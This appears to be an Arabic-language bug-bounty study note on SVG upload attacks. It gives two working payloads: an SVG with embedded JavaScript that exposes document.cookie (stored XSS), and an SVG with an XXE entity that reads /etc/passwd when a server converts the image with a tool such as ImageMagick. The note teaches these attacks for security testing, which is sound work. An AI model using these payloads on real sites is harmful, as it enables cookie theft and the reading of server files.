> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/03-file-upload-and-traversal/README|📁 03-file-upload-and-traversal]]

---

# 🖼️ الملفات الهجينة وحقن SVG XSS / XXE (Polyglots & SVG Injection)

> **المرحلة**: 07.3 | **الخطورة**: Medium / High | **متوسط المكافأة**: $1,000 - $4,000

---

## ⚡ 1. حقن كود XSS داخل صور SVG:
ملفات SVG هي في حقيقتها ملفات XML. إذا كان الموقع يقبل رفع SVG كصورة:
```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
   <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/>
   <script type="text/javascript">
      alert(document.cookie);
   </script>
</svg>
```
بمجرد فتح رابط الصورة في المتصفح، يتم تنفيذ كود الجافاسكريبت وسرقة الكوكيز!

---

## ⚡ 2. فحص ثغرة XXE عبر SVG:
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```
إذا قام السيرفر بتحويل الـ SVG إلى PNG عبر أداة مثل ImageMagick، فقد تظهر محتويات ملف `/etc/passwd` مرسومة داخل الصورة المولدة!
